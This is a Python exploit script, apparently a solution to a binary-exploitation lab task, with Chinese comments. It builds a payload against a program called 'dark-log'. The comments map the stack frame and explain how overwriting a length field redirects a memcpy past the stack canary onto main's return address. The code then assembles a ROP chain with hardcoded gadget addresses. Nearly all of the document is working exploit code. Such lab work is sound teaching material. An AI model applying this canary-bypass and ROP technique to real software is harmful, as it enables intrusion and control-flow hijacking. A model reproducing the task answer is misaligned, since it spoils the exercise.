#!/usr/bin/env python3
"""Task 7: build the Canary-bypass payload for attack/dark-log.

dark-log 的保护：Stack Canary（每层函数都有）+ NX + 非 PIE。
input() 的栈帧（rbp = R）：

    [R-0x120, R-0x0a1]  f.expression[128]   <- gets() 的目标
    [R-0x0a0, R-0x021]  f.logMsg[128]
    [R-0x020, R-0x01d]  f.len               <- gets() 可以越界改到它
    [R-0x01c, R-0x015]  f.pad[8]
    [R-0x008, R-0x001]  Canary              <- 必须原封不动
    [R+0x000, R+0x007]  Saved RBP
    [R+0x008, R+0x00f]  Return Address

溢出本身绕不过 Canary，但 `memcpy(f.logMsg + f.len, f.expression, 128)`
的**目的地址由我们可控的 f.len 决定**：把 f.len 设成 0xc8，目的地址就是
    R - 0xa0 + 0xc8 = R + 0x28
—— 这是 **main 的返回地址**，位于 Canary 之上 0x20 字节处。
于是 128 字节的拷贝整块落在 Canary 之上，两个函数的 Canary 都不受影响，
控制流在 main 正常返回的那一刻被接管。

链（从 main 的返回地址开始）：
    pop rdi ; ret        -> rdi = 4
    ret                  -> 对齐（main 返回后 %rsp ≡ 0，grade_eval 入口需 ≡ 8）
    grade_eval           -> 打印 "Hope A will be your grade!"
"""
import struct
import sys

POP_RDI = 0x4018A3    # pop rdi ; ret（__libc_csu_init 中错位得到）
RET = 0x4018A4        # ret
GRADE_EVAL = 0x401677
TARGET_OFFSET = 0xC8  # logMsg + 0xc8 == rbp + 0x28 == main 的返回地址


def p64(value):
    return struct.pack("<Q", value)


chain = p64(POP_RDI) + p64(4) + p64(RET) + p64(GRADE_EVAL)
payload = chain + b"\x90" * (128 - len(chain))   # f.expression[128]
payload += b"\x90" * 128                          # f.logMsg[128]
payload += struct.pack("<i", TARGET_OFFSET)       # f.len = 0xc8

assert len(payload) == 260        # 写到 f.len 为止，不碰 Canary（偏移 0x118）
assert b"\n" not in payload

sys.stdout.buffer.write(payload)
